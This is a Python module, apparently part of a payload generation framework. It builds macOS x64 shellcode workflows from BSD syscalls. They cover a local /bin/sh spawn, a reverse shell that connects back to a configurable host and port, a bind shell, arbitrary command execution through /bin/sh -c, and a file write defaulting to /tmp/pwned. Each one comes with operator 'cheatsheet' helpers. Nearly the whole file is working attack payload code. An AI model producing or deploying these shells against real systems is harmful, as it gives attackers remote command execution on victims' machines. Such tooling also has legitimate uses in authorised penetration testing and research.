"""macOS x64 reference workflows using the Syscall IR node with BSD syscall numbers.

Reference workflows:
  - execve_shell: execve("/bin/sh", NULL, NULL)
  - reverse_shell: socket, connect, dup2 x3, execve("/bin/sh")
  - bind_shell: socket, bind, listen, accept, dup2 x3, execve("/bin/sh")
  - exec_command: execve("/bin/sh", ["/bin/sh", "-c", cmd], NULL)
  - file_write: open, write, close, exit

macOS BSD syscall convention: number | 0x2000000.
Carry-flag error normalization is handled by the backend (lower_workflow_macos_x64),
so Compare nodes use the same SIGNED_NEGATIVE predicate as Linux.
"""
from __future__ import annotations

import socket as _socket
import struct as _struct

from ..macos_syscall_database import MACOS_SYSCALL_DATABASE
from ..payload_templates.base import TemplateConfig
from .ir import (
    AddressOf,
    AllocateLocal,
    AllocateStruct,
    Block,
    Compare,
    ConstructString,
    DefineConstant,
    Immediate,
    Input,
    Jump,
    NameRef,
    StoreLocal,
    SuccessPredicate,
    Syscall,
    Terminate,
    TerminateStyle,
    Workflow,
    WriteStructField,
    ZeroStruct,
)
from .reference import WorkflowTemplate
from .validator import validate

_SC = {name: rec.number for name, rec in MACOS_SYSCALL_DATABASE.items()}


def build_macos_execve_shell_workflow() -> Workflow:
    """execve("/bin/sh", NULL, NULL)."""
    return Workflow(
        name="ir_macos_execve_shell",
        blocks=(
            Block("entry", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=_SC["execve"],
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRMacOSExecveShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_macos_execve_shell_workflow())

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [("Shell", "/bin/sh")]


def build_macos_reverse_shell_workflow(
    lhost: str = "127.0.0.1",
    lport: int = 4444,
) -> Workflow:
    """socket -> connect -> dup2 x3 -> execve("/bin/sh")."""
    ip_packed = _struct.unpack("!I", _socket.inet_aton(lhost))[0]
    port_be = _struct.unpack("!H", _struct.pack("!H", lport))[0]

    return Workflow(
        name="ir_macos_reverse_shell",
        blocks=(
            Block("entry", (
                Syscall(
                    number=_SC["socket"],
                    arguments=(Immediate(2), Immediate(1), Immediate(0)),
                    result="sockfd",
                ),
                Compare(
                    "sockfd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="connect_phase",
                ),
            )),
            Block("connect_phase", (
                AllocateStruct("addr", "sockaddr_in"),
                ZeroStruct("addr"),
                WriteStructField("addr", "sin_family", Immediate(2)),
                WriteStructField("addr", "sin_port", Immediate(port_be)),
                WriteStructField("addr", "sin_addr", Immediate(ip_packed)),
                Syscall(
                    number=_SC["connect"],
                    arguments=(
                        NameRef("sockfd"),
                        AddressOf("addr"),
                        Immediate(16),
                    ),
                    result="conn_ret",
                ),
                Compare(
                    "conn_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="dup_phase",
                ),
            )),
            Block("dup_phase", (
                Syscall(_SC["dup2"], (NameRef("sockfd"), Immediate(2))),
                Syscall(_SC["dup2"], (NameRef("sockfd"), Immediate(1))),
                Syscall(_SC["dup2"], (NameRef("sockfd"), Immediate(0))),
                Jump("exec_phase"),
            )),
            Block("exec_phase", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=_SC["execve"],
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(_SC["exit"], (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRMacOSReverseShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_macos_reverse_shell_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        lhost = config.lhost or "127.0.0.1"
        lport = config.lport or 4444
        return build_macos_reverse_shell_workflow(lhost, lport)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Connect-back IP", config.lhost or "127.0.0.1"),
            ("Connect-back port", str(config.lport or 4444)),
        ]


# ---------------------------------------------------------------------------
# bind_shell: socket, bind, listen, accept, dup2 x3, execve
# ---------------------------------------------------------------------------


def build_macos_bind_shell_workflow(
    lport: int = 4444,
) -> Workflow:
    """socket -> bind -> listen -> accept -> dup2 x3 -> execve("/bin/sh")."""
    port_be = _struct.unpack("!H", _struct.pack("!H", lport))[0]

    return Workflow(
        name="ir_macos_bind_shell",
        blocks=(
            Block("entry", (
                Syscall(
                    number=_SC["socket"],
                    arguments=(Immediate(2), Immediate(1), Immediate(0)),
                    result="srvfd",
                ),
                Compare(
                    "srvfd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="bind_phase",
                ),
            )),
            Block("bind_phase", (
                AllocateStruct("addr", "sockaddr_in"),
                ZeroStruct("addr"),
                WriteStructField("addr", "sin_family", Immediate(2)),
                WriteStructField("addr", "sin_port", Immediate(port_be)),
                WriteStructField("addr", "sin_addr", Immediate(0)),
                Syscall(
                    number=_SC["bind"],
                    arguments=(
                        NameRef("srvfd"),
                        AddressOf("addr"),
                        Immediate(16),
                    ),
                    result="bind_ret",
                ),
                Compare(
                    "bind_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="listen_phase",
                ),
            )),
            Block("listen_phase", (
                Syscall(
                    number=_SC["listen"],
                    arguments=(NameRef("srvfd"), Immediate(1)),
                    result="listen_ret",
                ),
                Compare(
                    "listen_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="accept_phase",
                ),
            )),
            Block("accept_phase", (
                Syscall(
                    number=_SC["accept"],
                    arguments=(NameRef("srvfd"), Immediate(0), Immediate(0)),
                    result="clifd",
                ),
                Compare(
                    "clifd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="dup_phase",
                ),
            )),
            Block("dup_phase", (
                Syscall(_SC["dup2"], (NameRef("clifd"), Immediate(2))),
                Syscall(_SC["dup2"], (NameRef("clifd"), Immediate(1))),
                Syscall(_SC["dup2"], (NameRef("clifd"), Immediate(0))),
                Jump("exec_phase"),
            )),
            Block("exec_phase", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=_SC["execve"],
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(_SC["exit"], (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRMacOSBindShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_macos_bind_shell_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        lport = config.lport or 4444
        return build_macos_bind_shell_workflow(lport)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Bind port", str(config.lport or 4444)),
        ]


# ---------------------------------------------------------------------------
# exec_command: execve("/bin/sh", ["/bin/sh", "-c", cmd], NULL)
# ---------------------------------------------------------------------------


def build_macos_exec_command_workflow(
    command: str = "id",
) -> Workflow:
    """execve("/bin/sh", {"/bin/sh", "-c", command, NULL}, NULL)."""
    return Workflow(
        name="ir_macos_exec_command",
        blocks=(
            Block("entry", (
                ConstructString("shell", "/bin/sh"),
                ConstructString("dash_c", "-c"),
                ConstructString("cmd", command),
                AllocateLocal("argv0"),
                AllocateLocal("argv1"),
                AllocateLocal("argv2"),
                AllocateLocal("argv3"),
                StoreLocal("argv0", AddressOf("shell")),
                StoreLocal("argv1", AddressOf("dash_c")),
                StoreLocal("argv2", AddressOf("cmd")),
                StoreLocal("argv3", Immediate(0)),
                Syscall(
                    number=_SC["execve"],
                    arguments=(
                        AddressOf("shell"),
                        AddressOf("argv0"),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRMacOSExecCommandTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_macos_exec_command_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        command = config.command or "id"
        return build_macos_exec_command_workflow(command)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Command", config.command or "id"),
        ]


# ---------------------------------------------------------------------------
# file_write: open, write, close, exit
# ---------------------------------------------------------------------------


def build_macos_file_write_workflow(
    dst_path: str = "/tmp/pwned",
    content: str = "pwned\n",
) -> Workflow:
    """open(path, O_WRONLY|O_CREAT|O_TRUNC, 0644) -> write -> close -> exit.

    macOS open flags: O_WRONLY=1, O_CREAT=0x200, O_TRUNC=0x400 -> 0x601
    (differs from Linux where O_CREAT=0x40, O_TRUNC=0x200 -> 0x241).
    """
    open_flags = 0x601
    file_mode = 0x1A4

    return Workflow(
        name="ir_macos_file_write",
        blocks=(
            Block("entry", (
                ConstructString("fpath", dst_path),
                ConstructString("fcontent", content),
                DefineConstant("open_flags", open_flags),
                DefineConstant("file_mode", file_mode),
                Syscall(
                    number=_SC["open"],
                    arguments=(
                        AddressOf("fpath"),
                        NameRef("open_flags"),
                        NameRef("file_mode"),
                    ),
                    result="fd",
                ),
                Compare(
                    "fd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="write_phase",
                ),
            )),
            Block("write_phase", (
                DefineConstant("content_len", len(content)),
                Syscall(
                    number=_SC["write"],
                    arguments=(
                        NameRef("fd"),
                        AddressOf("fcontent"),
                        NameRef("content_len"),
                    ),
                ),
                Syscall(
                    number=_SC["close"],
                    arguments=(NameRef("fd"),),
                ),
                Syscall(_SC["exit"], (Immediate(0),)),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(_SC["exit"], (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRMacOSFileWriteTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_macos_file_write_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        dst_path = config.dst_path or "/tmp/pwned"
        command = config.command or "pwned\n"
        return build_macos_file_write_workflow(dst_path, command)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("File path", config.dst_path or "/tmp/pwned"),
            ("Content", config.command or "pwned\\n"),
        ]
